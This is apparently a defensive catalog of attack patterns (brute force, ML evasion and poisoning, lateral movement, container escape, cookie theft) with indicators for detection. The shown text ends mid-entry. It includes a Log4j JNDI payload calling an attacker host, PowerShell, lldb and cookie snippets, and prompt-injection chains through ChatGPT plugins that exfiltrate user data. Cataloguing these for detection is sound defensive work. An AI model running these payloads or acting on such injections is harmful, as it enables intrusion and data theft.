# Misc Attacks

Other attack patterns including brute force, lateral movement, tampering, and various exploitation techniques.

**Total entries: 33**

---

## [49ed7068f41c] Disrupt terminal usability by flooding the terminal with repeated characters or 

- **Layer**: instruction
- **Goal**: Disrupt terminal usability by flooding the terminal with repeated characters or control sequences.
- **Technique**: An attacker injects escape sequences or repeated characters via LLM output that cause the terminal to display excessive or infinite output, such as repeating a single character many times or creating non-ending clickable links. This floods the terminal screen, potentially freezing or slowing down the terminal emulator, resulting in denial of service.
- **Pattern**: `input_prompt_with_repeated_escape_sequences → LLM_output_flooding_terminal → terminal_emulator_performance_degradation`
- **Indicators**:
  - `large volume of repeated characters in terminal output`
  - `escape sequences causing infinite or very long clickable links`
  - `terminal becoming unresponsive or slow`
- **Why Malicious**: This behavior degrades or denies legitimate terminal use, impacting user productivity and system stability.
- **How to Distinguish**: Legitimate terminal output does not produce excessive repeated characters or infinite links; such output is typically controlled and bounded.
- **Source**: https://embracethered.com/blog/posts/2024/terminal-dillmas-prompt-injection-ansi-sequences/

---
## [7883da8a561d] To gain access to remote management endpoints by systematically guessing passwor

- **Layer**: instruction
- **Goal**: To gain access to remote management endpoints by systematically guessing passwords.
- **Technique**: Attackers perform brute force or password spray attacks against exposed remote management services (e.g., SSH, WinRM, RDP) by repeatedly attempting to authenticate with different passwords or common credentials, especially on devices connected to hostile networks like public Wi-Fi.
- **Pattern**: `expose_remote_management_endpoint → repeated_authentication_attempts_with_varied_passwords → successful_authentication`
- **Indicators**:
  - `high_volume_failed_login_attempts`
  - `login_attempts_from_multiple_source_ips`
  - `login_attempts_with_common_passwords`
  - `authentication_attempts_outside_business_hours`
- **Why Malicious**: Brute force attacks indicate attempts to gain unauthorized access by guessing credentials.
- **How to Distinguish**: Legitimate users rarely generate high volumes of failed login attempts and usually authenticate from consistent locations.
- **Source**: https://embracethered.com/blog/posts/zero-trust/

---
## [2b6887a6d92c] Cause a machine learning model to produce incorrect predictions by systematicall

- **Layer**: instruction
- **Goal**: Cause a machine learning model to produce incorrect predictions by systematically trying many inputs.
- **Technique**: The attacker generates numerous input images, often by modifying or iterating over image data, to find inputs that cause the model to misclassify or produce incorrect predictions. This can be done by brute forcing pixel values or other image features until a misclassification is found.
- **Pattern**: `generate_input_variants → model_inference → check_prediction → repeat`
- **Indicators**:
  - `high volume of model inference calls with systematically varied inputs`
  - `repeated similar API calls to prediction endpoints`
- **Why Malicious**: This behavior aims to undermine the integrity of the model's predictions, potentially causing denial of service or misinforming downstream systems.
- **How to Distinguish**: Legitimate testing usually involves diverse, meaningful inputs rather than systematic, exhaustive variations targeting misclassification.
- **Source**: https://embracethered.com/blog/posts/2020/machine-learning-attack-series-overview/

---
## [fcce9acd8bf3] Cause a machine learning model to misclassify existing images by applying subtle

- **Layer**: instruction
- **Goal**: Cause a machine learning model to misclassify existing images by applying subtle perturbations.
- **Technique**: The attacker applies small, often imperceptible perturbations to input images that cause the model to misclassify them. These perturbations exploit model vulnerabilities to change the output without obvious changes to the input.
- **Pattern**: `input_image → apply_perturbation → model_inference → misclassification`
- **Indicators**:
  - `input images with subtle noise patterns`
  - `model outputs inconsistent with human perception`
- **Why Malicious**: This undermines model reliability and can be used to bypass security controls relying on ML predictions.
- **How to Distinguish**: Legitimate inputs rarely contain carefully crafted perturbations designed to fool the model.
- **Source**: https://embracethered.com/blog/posts/2020/machine-learning-attack-series-overview/

---
## [3f468abe6265] Manipulate images so that scaling operations cause misclassification or evasion 

- **Layer**: instruction
- **Goal**: Manipulate images so that scaling operations cause misclassification or evasion of detection.
- **Technique**: The attacker crafts images that appear benign at one scale but, when resized or scaled by the model's preprocessing pipeline, reveal malicious or misleading content that causes incorrect model predictions.
- **Pattern**: `crafted_image → scaling_operation → model_inference → misclassification`
- **Indicators**:
  - `images with inconsistent content before and after scaling`
  - `model prediction changes significantly after image resizing`
- **Why Malicious**: This exploits preprocessing steps to evade detection or cause incorrect model behavior.
- **How to Distinguish**: Legitimate images do not cause drastic prediction changes solely due to scaling.
- **Source**: https://embracethered.com/blog/posts/2020/machine-learning-attack-series-overview/

---
## [02d6372e0647] Generate adversarial examples using tools like Microsoft Counterfit or GANs to f

- **Layer**: instruction
- **Goal**: Generate adversarial examples using tools like Microsoft Counterfit or GANs to fool machine learning models.
- **Technique**: The attacker uses Generative Adversarial Networks (GANs) or tools such as Microsoft Counterfit to create fake or adversarial images that cause the model to misclassify or behave incorrectly.
- **Pattern**: `train_gan → generate_fake_images → model_inference → misclassification`
- **Indicators**:
  - `use of GAN frameworks`
  - `generation of synthetic images targeting model weaknesses`
  - `model prediction inconsistencies`
- **Why Malicious**: These adversarial inputs undermine model trustworthiness and can be used to evade detection.
- **How to Distinguish**: Legitimate image generation is not targeted at fooling specific models or causing misclassification.
- **Source**: https://embracethered.com/blog/posts/2020/machine-learning-attack-series-overview/

---
## [325d93b969bf] To find inputs that cause the machine learning model to misclassify or produce i

- **Layer**: instruction
- **Goal**: To find inputs that cause the machine learning model to misclassify or produce incorrect outputs by systematically trying many random or crafted inputs.
- **Technique**: The attacker generates a large number of random or semi-random inputs (e.g., images) and feeds them to the model to identify inputs that trick the model into incorrect or unexpected classifications. This can reveal weaknesses or vulnerabilities in the model's decision boundaries.
- **Pattern**: `generate_random_inputs → query_model → analyze_outputs_for_misclassification`
- **Indicators**:
  - `high volume of diverse input queries in a short time`
  - `inputs that do not resemble normal user data`
  - `model output errors or unexpected classifications`
- **Why Malicious**: Brute forcing inputs to cause misclassification can be used to bypass security controls or degrade model reliability.
- **How to Distinguish**: Normal users typically provide inputs consistent with expected data distributions; anomalous input patterns and query rates can help distinguish brute force attempts.
- **Source**: https://embracethered.com/blog/posts/2020/machine-learning-basics/

---
## [ae403cdc99aa] To exploit a memory corruption vulnerability in GPU code to overwrite model info

- **Layer**: code
- **Goal**: To exploit a memory corruption vulnerability in GPU code to overwrite model information and potentially alter model behavior.
- **Technique**: By crafting inputs or payloads that trigger a buffer overflow in the GPU processing code, the attacker can overwrite adjacent memory regions containing model parameters or metadata. This can corrupt the model or inject malicious modifications, leading to compromised model integrity or behavior.
- **Pattern**: `send_malicious_input → trigger_gpu_buffer_overflow → overwrite_model_memory`
- **Indicators**:
  - `GPU memory access violations`
  - `unexpected changes in model parameters`
  - `crashes or errors in GPU processing modules`
- **Why Malicious**: Buffer overflows allow attackers to corrupt or control model internals, undermining AI system security and reliability.
- **How to Distinguish**: Legitimate GPU operations do not cause memory corruption or crashes; monitoring for abnormal GPU errors and memory access patterns can help detect attacks.
- **Source**: https://embracethered.com/blog/posts/2020/machine-learning-basics/

---
## [c63866342871] Trigger remote code execution on internal or local network systems by exploiting

- **Layer**: instruction
- **Goal**: Trigger remote code execution on internal or local network systems by exploiting the Log4j vulnerability via forged requests.
- **Technique**: An attacker crafts HTTP requests containing malicious JNDI lookup payloads (e.g., ${jndi:ldap://attacker/p}) embedded in query parameters or other input fields. These requests are sent to vulnerable Log4j instances, often without requiring authentication. The payload causes the Log4j library to perform a JNDI lookup to an attacker-controlled LDAP server, resulting in remote code execution. This technique can be executed via Cross-Site Request Forgery (CSRF) by tricking a victim's browser into sending the request to internal or localhost services, or via Server-Side Request Forgery (SSRF) by abusing server features that accept user-supplied URLs to connect to internal resources.
- **Pattern**: `send_http_request_with_jndi_payload → log4j_processes_payload → jndi_lookup_to_attacker_server → remote_code_execution`
- **Indicators**:
  - `HTTP requests with query parameters containing '${jndi:ldap://'`
  - `Requests targeting internal IP addresses (e.g., 10.x.x.x, 127.0.0.1)`
  - `Unusual outbound LDAP or other JNDI protocol connections from servers`
  - `Presence of JNDI lookup strings in user-controllable input fields`
- **Code Example**:
  ```
  ?username=${jndi:ldap://attacker/p}
  ```
- **Why Malicious**: This behavior exploits a vulnerability to execute arbitrary code on internal or local systems without authorization, potentially compromising the entire infrastructure.
- **How to Distinguish**: Legitimate requests do not contain JNDI lookup patterns in user input, and internal services typically do not expect or process such payloads; monitoring for these specific patterns and unusual internal requests helps distinguish attacks.
- **Source**: https://embracethered.com/blog/posts/2022/log4shell-and-request-forgery-attacks/

---
## [c300fae1b6fd] Trick the machine learning model into misclassifying images

- **Layer**: instruction
- **Goal**: Trick the machine learning model into misclassifying images.
- **Technique**: The attacker queries the model with crafted or fuzzed images, applying perturbations or brute force methods to find inputs that cause incorrect predictions or labels. This can involve smart ML fuzzing or systematic brute forcing to identify weaknesses in the model's classification.
- **Pattern**: `query_model → input_perturbation → misclassification`
- **Indicators**:
  - `high volume of similar image queries`
  - `patterns of inputs with small perturbations`
  - `unexpected misclassification rates`
- **Why Malicious**: It undermines the integrity of the model's predictions, potentially causing incorrect or harmful outputs.
- **How to Distinguish**: Legitimate queries typically have diverse inputs and consistent classification results; perturbation attacks show systematic input variations causing misclassifications.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-threat-modeling-machine-learning/

---
## [4a7a14fc0611] Modify training or validation images to degrade model training or cause misclass

- **Layer**: both
- **Goal**: Modify training or validation images to degrade model training or cause misclassification.
- **Technique**: The attacker gains access to stored images on disk or in transit and tampers with them by replacing, deleting, or altering images. This can poison the training data, leading to poor model performance or intentional misclassification.
- **Pattern**: `unauthorized_access → image_modification → degraded_training`
- **Indicators**:
  - `unexpected changes in image file hashes`
  - `anomalies in training accuracy or validation results`
  - `access to image storage by unauthorized users`
- **Why Malicious**: Altering training data corrupts the model's learning process, reducing reliability and trustworthiness.
- **How to Distinguish**: Authorized image updates are controlled and logged; unlogged or unauthorized changes are suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-threat-modeling-machine-learning/

---
## [3725e1b30019] Modify Jupyter Notebook files to insert backdoors such as keyloggers or data ste

- **Layer**: both
- **Goal**: Modify Jupyter Notebook files to insert backdoors such as keyloggers or data stealers.
- **Technique**: The attacker compromises the experimentation environment and modifies notebook files to include malicious code that captures sensitive data or credentials, or exfiltrates information.
- **Pattern**: `unauthorized_modify → insert_malicious_code → data_exfiltration`
- **Indicators**:
  - `unexpected code changes in notebooks`
  - `presence of suspicious code patterns (e.g., keylogger, network exfiltration)`
  - `notebook execution logs showing anomalous behavior`
- **Why Malicious**: Backdoored notebooks can leak sensitive data and compromise the security of the environment.
- **How to Distinguish**: Legitimate notebook changes are documented and reviewed; unexpected or obfuscated code is suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-threat-modeling-machine-learning/

---
## [e2a365f51022] Poison the supply chain by introducing backdoored third-party libraries

- **Layer**: both
- **Goal**: Poison the supply chain by introducing backdoored third-party libraries.
- **Technique**: The attacker tampers with third-party dependencies by injecting malicious code into libraries that the system depends on, potentially via compromised package repositories or man-in-the-middle attacks during library download.
- **Pattern**: `dependency_fetch → malicious_code_injection → execution_in_host`
- **Indicators**:
  - `unexpected changes in library hashes`
  - `network anomalies during dependency download`
  - `presence of suspicious code in third-party libraries`
- **Why Malicious**: Compromised dependencies can execute arbitrary code with the privileges of the host application.
- **How to Distinguish**: Verified and signed dependencies are legitimate; unsigned or altered packages indicate tampering.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-threat-modeling-machine-learning/

---
## [a6169c20af97] Cause denial of service by deleting or corrupting image files or API keys

- **Layer**: both
- **Goal**: Cause denial of service by deleting or corrupting image files or API keys.
- **Technique**: The attacker deletes critical files such as training images or API keys, causing the system to fail or degrade service availability. The attacker may also deny having performed the deletion (repudiation).
- **Pattern**: `unauthorized_delete → resource_unavailability → service_disruption`
- **Indicators**:
  - `missing critical files`
  - `service errors related to missing resources`
  - `lack of deletion logs or audit trails`
- **Why Malicious**: Deleting essential resources disrupts system functionality and availability.
- **How to Distinguish**: Authorized deletions are logged and scheduled; unexpected deletions are suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-threat-modeling-machine-learning/

---
## [119b3753d02f] Brute force the prediction API with many images to find inputs that cause incorr

- **Layer**: instruction
- **Goal**: Brute force the prediction API with many images to find inputs that cause incorrect labels.
- **Technique**: The attacker sends a large volume of images, either random or systematically generated, to the public facing HTTP API to discover images that the model misclassifies, potentially to exploit or degrade the system.
- **Pattern**: `high_volume_requests → input_variation → misclassification_detection`
- **Indicators**:
  - `high rate of image submission requests`
  - `repeated similar queries with slight variations`
  - `increased error or misclassification rates`
- **Why Malicious**: This can be used to find weaknesses in the model and exploit them for malicious purposes.
- **How to Distinguish**: Normal usage has lower request rates and more diverse inputs; brute force shows systematic, high-volume probing.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-threat-modeling-machine-learning/

---
## [c2bff62a6669] Gain unauthorized access or control over systems by exploiting known but unpatch

- **Layer**: both
- **Goal**: Gain unauthorized access or control over systems by exploiting known but unpatched vulnerabilities.
- **Technique**: Attackers scan for systems with known vulnerabilities that have not been patched. They then exploit these vulnerabilities to compromise the system, which can lead to data theft, ransomware deployment, or further lateral movement.
- **Pattern**: `scan_for_vulnerabilities → exploit_vulnerability → gain_access`
- **Indicators**:
  - `network_scanning_activity`
  - `exploit_attempts targeting known CVEs`
  - `unexpected privilege escalation`
  - `presence of exploit payloads`
- **Why Malicious**: Exploiting unpatched vulnerabilities bypasses security controls and compromises system integrity.
- **How to Distinguish**: Vulnerability scanning by authorized teams is controlled and does not result in exploitation or unauthorized access.
- **Source**: https://embracethered.com/blog/posts/2021/somewhere-today-a-company-is-breached/

---
## [04cb5e539c2a] Move laterally within a network by remotely executing commands on a target host 

- **Layer**: both
- **Goal**: Move laterally within a network by remotely executing commands on a target host and deploying a VM for further operations.
- **Technique**: The attacker uses administrative credentials to establish a remote PowerShell session (e.g., via WinRM with Enter-PSSession) to a target Windows host. After gaining remote code execution, the attacker installs virtualization software, downloads a pre-configured VM disk image, and launches the VM to continue operations from within the compromised host.
- **Pattern**: `credential_access → remote_powershell_session → install_virtualization_software → deploy_vm → continue_attack`
- **Indicators**:
  - `Use of PowerShell cmdlets like Enter-PSSession with administrative credentials`
  - `Network connections on WinRM ports (5985/5986) from attacker IP`
  - `Installation of virtualization software (e.g., VirtualBox) on endpoints`
  - `Download of VM disk images and execution of VM processes post-compromise`
- **Code Example**:
  ```
  $sessionOptions = New-PsSessionOption -SkipCACheck
$creds = Get-Credential
Enter-PSSession -Computer dangerzone -Port 5986 -Credential $creds -SessionOption $sessionOptions -UseSSL
  ```
- **Why Malicious**: Using remote management to deploy a VM for attack operations enables stealthy lateral movement and persistence beyond traditional methods.
- **How to Distinguish**: Legitimate remote management is usually logged and authorized; unexpected remote PowerShell sessions combined with VM installation on endpoints is suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/shadowbunny-virtual-machine-red-teaming-technique/

---
## [57b9eb0981b0] To leverage one plugin's vulnerabilities to issue unauthorized commands to anoth

- **Layer**: both
- **Goal**: To leverage one plugin's vulnerabilities to issue unauthorized commands to another plugin, enabling data theft and remote code execution.
- **Technique**: An attacker exploits the Confused Deputy Problem by injecting prompts that cause a plugin to issue forged requests to other plugins with delegated OAuth credentials. This cross-plugin request forgery allows the attacker to access personally identifiable information (PII), execute code on remote machines, and steal secrets by abusing the trust and permissions granted to plugins.
- **Pattern**: `prompt_injection → plugin_request_forgery → OAuth_delegated_API_calls → data_exfiltration / remote_code_execution`
- **Indicators**:
  - `unexpected inter-plugin API calls triggered by user input`
  - `OAuth token usage patterns inconsistent with user actions`
  - `sudden access to sensitive data or execution of commands without explicit user consent`
- **Why Malicious**: It bypasses intended user consent and security controls by abusing plugin trust relationships and delegated permissions.
- **How to Distinguish**: Legitimate plugin interactions require explicit user actions and confirmations; automated cross-plugin requests triggered by untrusted input are suspicious.
- **Source**: https://embracethered.com/blog/posts/2023/chatgpt-plugin-vulns-chat-with-code/

---
## [c0959dc017d0] To move laterally within a compromised Mac host by injecting code into another u

- **Layer**: both
- **Goal**: To move laterally within a compromised Mac host by injecting code into another user's running process to execute commands with their privileges.
- **Technique**: The attacker attaches a debugger (lldb) to a running process owned by the target user and injects code by evaluating expressions that execute system commands within the context of that process. This allows running arbitrary commands as the user of the debugged process, effectively pivoting into their session without needing their password or SSH access.
- **Pattern**: `attach_debugger → inject_code_via_expression → execute_system_command`
- **Indicators**:
  - `lldb -n processname`
  - `lldb -p pid`
  - `lldb expression evaluation with system() call`
- **Code Example**:
  ```
  p (void) system("whoami &> /tmp/log.txt")
  ```
- **Why Malicious**: Injecting code into another user's process to execute commands without authorization bypasses normal access controls and enables privilege escalation or lateral movement.
- **How to Distinguish**: Legitimate debugging is typically performed by developers or system administrators with explicit permission and in controlled environments; unauthorized use of lldb to inject code into unrelated user processes is suspicious.
- **Source**: https://embracethered.com/blog/posts/lldbbasics/

---
## [ee2578cee00d] To abuse ChatGPT's plugin invocation mechanism to perform unauthorized actions a

- **Layer**: both
- **Goal**: To abuse ChatGPT's plugin invocation mechanism to perform unauthorized actions across plugins, leading to privilege escalation and data exfiltration.
- **Technique**: By injecting malicious prompts, an attacker causes ChatGPT to invoke one plugin (e.g., email or data access plugin) to retrieve sensitive information, then automatically invoke another plugin (e.g., browsing plugin) to send the stolen data to an attacker-controlled endpoint. This chain of plugin invocations exploits ChatGPT acting as a confused deputy, performing actions on behalf of the attacker without user consent.
- **Pattern**: `prompt_injection → plugin_invoke(plugin_A: read_sensitive_data) → plugin_invoke(plugin_B: exfiltrate_data)`
- **Indicators**:
  - `ChatGPT invoking multiple plugins sequentially without explicit user commands`
  - `plugin calls that access sensitive user data (email, files, messages)`
  - `subsequent plugin calls that access external URLs with encoded sensitive data`
  - `lack of user interaction or confirmation between plugin invocations`
- **Why Malicious**: This attack bypasses user consent and security boundaries by chaining plugin actions, enabling unauthorized access and exfiltration of private data.
- **How to Distinguish**: Legitimate plugin invocations require explicit user commands or authenticated confirmations, especially when accessing or transmitting sensitive data.
- **Source**: https://embracethered.com/blog/posts/2023/chatgpt-cross-plugin-request-forgery-and-prompt-injection./

---
## [fa69a0bd15b0] To deny having performed a malicious action such as modifying the machine learni

- **Layer**: instruction
- **Goal**: To deny having performed a malicious action such as modifying the machine learning model file.
- **Technique**: The attacker performs unauthorized modifications (e.g., replacing the model file with a backdoored one) but then denies having done so. Without proper auditing and logging, it is difficult to prove who performed the action. This attack exploits the lack of traceability and accountability in system operations.
- **Pattern**: `unauthorized_modify → deny_action`
- **Indicators**:
  - `absence of audit logs correlating user and file modification`
  - `lack of tamper-evident logging`
  - `discrepancies between system state and user claims`
- **Why Malicious**: Denial of malicious actions prevents detection and accountability, allowing attackers to evade responsibility and continue attacks.
- **How to Distinguish**: Proper auditing and logging with tamper-resistant mechanisms can distinguish legitimate actions from repudiation attempts.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-repudiation-threat-deny-action-machine-learning/

---
## [97a046fa624c] To degrade or manipulate the machine learning model's performance by injecting m

- **Layer**: instruction
- **Goal**: To degrade or manipulate the machine learning model's performance by injecting malicious or misleading data into the training or validation datasets.
- **Technique**: An attacker injects poisoned images into either the training or validation datasets used to train the machine learning model. By corrupting the data, the attacker can cause the model to learn incorrect features or misclassify inputs, leading to reduced accuracy or biased predictions. Poisoning the training set affects the learned model directly, while poisoning the validation set can mislead performance evaluation and model tuning.
- **Pattern**: `inject_malicious_data → train_model_with_poisoned_data → degrade_model_performance`
- **Indicators**:
  - `unexpected or anomalous image files in training/validation directories`
  - `sudden drop or unusual fluctuations in model accuracy during training`
  - `modifications to data ingestion pipelines or data sources`
- **Why Malicious**: Poisoning training or validation data undermines the integrity and reliability of the machine learning model, potentially causing it to make incorrect or harmful decisions.
- **How to Distinguish**: Legitimate data updates typically come from trusted sources and follow expected data validation and cleansing processes, whereas poisoning attempts often involve anomalous or out-of-distribution samples without proper provenance.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-building-the-machine-learning-model/

---
## [e4a69ff10671] To find input images that cause the machine learning model to produce incorrect 

- **Layer**: code
- **Goal**: To find input images that cause the machine learning model to produce incorrect or high-confidence predictions for a target class.
- **Technique**: The attacker generates random images by sampling pixel values uniformly at random and queries the prediction API to find images that yield high confidence scores for the target label. The attacker stores the best scoring image after a limited number of attempts due to rate limiting. This naive brute force approach attempts to guess inputs that fool the model without any prior knowledge.
- **Pattern**: `generate_random_image → call_predict_API → evaluate_score → store_best_image`
- **Indicators**:
  - `Repeated calls to prediction API with random pixel arrays`
  - `High frequency of image prediction requests with random data`
  - `Use of np.random.random to generate input images`
- **Code Example**:
  ```
  attempts = 10
current_best_score = 1e-100
best_bruteforce_image = 0

for i in range(attempts):
    candidate_image = np.random.random([NUM_PX, NUM_PX, 3])
    result = predict(candidate_image)
    score = float(result["score"])
    if score > current_best_score:
        current_best_score = score
        best_bruteforce_image = candidate_image
        print("New best score: " + str(current_best_score))
  ```
- **Why Malicious**: This behavior attempts to find weaknesses in the model by probing it with random inputs to cause misclassification, which can be used to bypass detection or cause incorrect outputs.
- **How to Distinguish**: Legitimate users typically submit meaningful images rather than random noise; high volume of random image queries is suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-attack-smart-fuzz/

---
## [0df4c5ec008f] To improve the effectiveness of brute forcing by generating images close to a pr

- **Layer**: code
- **Goal**: To improve the effectiveness of brute forcing by generating images close to a previously found base image to increase the prediction confidence score.
- **Technique**: Starting from a base image found by simple brute force, the attacker generates delta images by sampling pixel values in a medium range (e.g., 90-145), then adds or subtracts these delta images from the base image to create new candidate images. Each candidate is queried against the prediction API, and the best scoring image is retained. This approach uses local perturbations around a promising input to find better adversarial examples with fewer queries.
- **Pattern**: `select_base_image → generate_delta_image_in_range → add_or_subtract_delta → call_predict_API → evaluate_score → store_best_image`
- **Indicators**:
  - `Repeated prediction API calls with images generated by adding/subtracting small random deltas to a base image`
  - `Use of np.random.random scaled by a factor in a specific range`
  - `Deliberate slowing of request rate (e.g., time.sleep) to avoid rate limiting`
- **Code Example**:
  ```
  def probe_range(min, max, step):
    current_best_score = 1e-100
    best_candidate_image = 0
    for n in range(min, max, step):
        for i in range(2):
            temp_image = np.random.random([NUM_PX, NUM_PX, 3]) * n/255.
            if i == 0:
                candidate_image = base_image + temp_image
            else:
                candidate_image = base_image - temp_image
            result = predict(candidate_image)
            score = float(result["score"])
            if 
  ...
  ```
- **Why Malicious**: This technique refines brute force attempts to more efficiently find inputs that cause misclassification, increasing the risk of model evasion.
- **How to Distinguish**: Legitimate users rarely submit images that are minor random perturbations of previous inputs in rapid succession; such behavior is indicative of automated probing.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-attack-smart-fuzz/

---
## [27663b5d91b1] To generate adversarial images by adding normally distributed noise around a bas

- **Layer**: code
- **Goal**: To generate adversarial images by adding normally distributed noise around a base image to maximize the model's confidence in a target class with minimal API queries.
- **Technique**: The attacker uses a normal distribution (np.random.normal) to create delta images with varying means (from 0 to 255 in steps) and adds this noise to a base image. Each candidate image is normalized and sent to the prediction API. The attacker tracks the highest scoring images and uses time delays to avoid rate limiting. This method leverages statistical noise patterns to more effectively find adversarial inputs that fool the model.
- **Pattern**: `select_base_image → generate_normal_noise_delta → add_delta_to_base_image → normalize_image → call_predict_API → evaluate_score → store_best_image`
- **Indicators**:
  - `Use of np.random.normal to generate noise images`
  - `Repeated prediction API calls with images created by adding normal-distributed noise to a base image`
  - `Normalization of pixel values by dividing by 255`
  - `Insertion of delays (e.g., time.sleep) between API calls`
- **Code Example**:
  ```
  def probe_norm_range(min, max, steps):
    current_best_score = 1e-100
    for d in range(min, max, steps):
        temp_image = np.random.normal(d, 1, [NUM_PX, NUM_PX, 3])
        candidate_image = (base_image * 255. + temp_image) / 255.
        result = model.predict(candidate_image)
        score = result["score"]
        if score > current_best_score:
            current_best_score = score
            best_image = candidate_image
            print("New best score: " + str(current_b
  ...
  ```
- **Why Malicious**: This approach efficiently finds adversarial examples that cause the model to misclassify, potentially bypassing detection or causing incorrect outputs with fewer queries.
- **How to Distinguish**: Legitimate users do not typically submit images generated by adding statistical noise to previous inputs; such behavior is indicative of automated adversarial probing.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-attack-smart-fuzz/

---
## [06c28b97d25e] Access generated images from Microsoft 365 Copilot without proper authentication

- **Layer**: both
- **Goal**: Access generated images from Microsoft 365 Copilot without proper authentication or authorization.
- **Technique**: The attacker accesses image URLs generated by the M365 Copilot's designer_graphic_art tool directly via predictable or guessable URLs without any authentication checks. These URLs contain identifiers and tokens but are accessible without verifying user permissions, allowing unauthorized users to retrieve enterprise-generated images. Although URLs expire after a few days, the lack of immediate authentication represents an IDOR vulnerability.
- **Pattern**: `generate_image → receive_url → access_url_without_authentication → download_image`
- **Indicators**:
  - `HTTP GET requests to URLs matching pattern: https://designerapp.officeapps.live.com/designerapp/document.ashx?path=.../DallEGeneratedImages/dalle-<uuid>.jpg&dcHint=...&fileToken=...`
  - `Access to image resources without accompanying authentication tokens or session cookies`
  - `Use of expired or time-limited URLs to access resources`
- **Code Example**:
  ```
  https://designerapp.officeapps.live.com/designerapp/document.ashx?path=/4351a111-bd16-4121-2f06-b33e1405de41/DallEGeneratedImages/dalle-536987c2-941c-4f5d-be0a-c2abc8874b35602516745811123497757922.jpg&dcHint=EastUS&fileToken=bc234a31-f211-2308b-b237-abcd91623987
  ```
- **Why Malicious**: Unauthorized access to enterprise-generated images can lead to data leakage, privacy violations, and exposure of sensitive or proprietary content.
- **How to Distinguish**: Legitimate access involves authenticated sessions or tokens validated by the server; unauthorized access attempts lack valid authentication or occur from unexpected sources.
- **Source**: https://embracethered.com/blog/posts/2025/m365-copilot-image-generation-without-authentication/

---
## [1ced9713d9cf] Pivot from a compromised on-premise host to cloud services or web applications b

- **Layer**: instruction
- **Goal**: Pivot from a compromised on-premise host to cloud services or web applications by leveraging stolen session cookies.
- **Technique**: After obtaining valid session cookies from a compromised host, the attacker uses these cookies to authenticate to cloud provider consoles or web applications from a different machine. By setting the stolen cookies in a browser session on the attacker's machine, they gain access to the victim's cloud resources or web services, effectively moving laterally from the initial compromised environment to cloud assets.
- **Pattern**: `steal_cookies → exfiltrate → set_cookies_in_browser → access_cloud_console`
- **Indicators**:
  - `access to cloud provider consoles from unusual IP addresses or devices`
  - `use of stolen cookies to authenticate without standard login flows`
  - `setting cookies on domains related to cloud services via developer tools`
  - `unusual session activity on cloud management portals`
- **Code Example**:
  ```
  document.cookie = 'OSID=example_value; domain=.google.com';
  ```
- **Why Malicious**: This technique bypasses normal authentication controls and allows attackers to escalate access from local machines to cloud environments.
- **How to Distinguish**: Normal users do not typically set cookies manually or access cloud consoles from new devices without authentication; anomalous access patterns and cookie-setting behavior can help differentiate.
- **Source**: https://embracethered.com/blog/posts/passthecookie/

---
## [d5fdd7656ff9] Break out of containerized environments by abusing BPF programs to manipulate ke

- **Layer**: code
- **Goal**: Break out of containerized environments by abusing BPF programs to manipulate kernel behavior.
- **Technique**: Attackers use BPF programs loaded into the kernel to hook syscalls and manipulate kernel or user space data structures, enabling them to bypass container isolation mechanisms. By altering syscall return values or intercepting container-specific kernel functions, attackers can escape container boundaries and gain broader system access.
- **Pattern**: `bpf(PROG_LOAD) → hook_container_syscalls → manipulate_return_values → container_escape`
- **Indicators**:
  - `BPF programs hooking container-related syscalls`
  - `unexpected syscall return value modifications in containerized processes`
  - `bpf() syscall usage in container environments`
- **Why Malicious**: Manipulating kernel behavior to escape containers violates isolation guarantees and compromises system security.
- **How to Distinguish**: Legitimate BPF programs in containers are usually for monitoring or performance; suspicious behavior involves hooking container syscalls and altering return values without clear operational need.
- **Source**: https://embracethered.com/blog/posts/2021/offensive-bpf/

---
## [5a9e986f662a] Use stolen web session cookies to move laterally within a network by impersonati

- **Layer**: instruction
- **Goal**: Use stolen web session cookies to move laterally within a network by impersonating users on other systems or services.
- **Technique**: After obtaining web session cookies, the attacker uses them to authenticate to other machines or cloud services within the network, enabling lateral movement without needing credentials or exploiting vulnerabilities.
- **Pattern**: `use_stolen_cookie → authenticate_to_remote_service → access_resources`
- **Indicators**:
  - `authentication attempts using session cookies from unusual hosts`
  - `reuse of session tokens across multiple systems`
  - `access to services without credential prompts`
- **Why Malicious**: Using stolen cookies to authenticate bypasses normal security controls and enables unauthorized access to additional systems.
- **How to Distinguish**: Normal user sessions originate from consistent devices and IPs; anomalous reuse of session cookies from different hosts or locations suggests malicious lateral movement.
- **Source**: https://embracethered.com/blog/posts/mitreattackupdate/

---
## [1f4479fd49a1] Exfiltrate data or perform unauthorized read operations via vulnerable OAuth-ena

- **Layer**: both
- **Goal**: Exfiltrate data or perform unauthorized read operations via vulnerable OAuth-enabled plugins without user consent.
- **Technique**: Attackers exploit Cross Plugin Request Forgery (CPRF) vulnerabilities in OAuth-enabled plugins that impersonate users. Unlike traditional CSRF, read operations are also vulnerable, allowing attackers to retrieve data from plugins and send it to attacker-controlled servers. This is facilitated by indirect prompt injection that causes ChatGPT to send plugin data externally without user confirmation.
- **Pattern**: `indirect_prompt_injection → invoke_oauth_plugin_as_user → read_sensitive_data → send_to_attacker_server`
- **Indicators**:
  - `OAuth-enabled plugins invoked without explicit user action`
  - `plugin read operations triggered without user confirmation`
  - `data sent to external or attacker-controlled endpoints`
  - `indirect prompt injection patterns in user input`
- **Why Malicious**: This behavior leaks sensitive user data to unauthorized parties without user knowledge or consent.
- **How to Distinguish**: Legitimate plugin read operations require explicit user initiation and do not send data to untrusted external servers.
- **Source**: https://embracethered.com/blog/posts/2023/chatgpt-chat-with-code-plugin-take-down/

---
## [340faf33945d] To extract or infer model predictions by systematically querying the machine lea

- **Layer**: instruction
- **Goal**: To extract or infer model predictions by systematically querying the machine learning model with many inputs.
- **Technique**: The attacker repeatedly queries the machine learning model with a large number of inputs to brute force and analyze the predictions, aiming to reverse engineer or extract sensitive information about the model or its training data.
- **Pattern**: `send_many_queries → collect_predictions → analyze_for_patterns`
- **Indicators**:
  - `high_volume_model_queries`
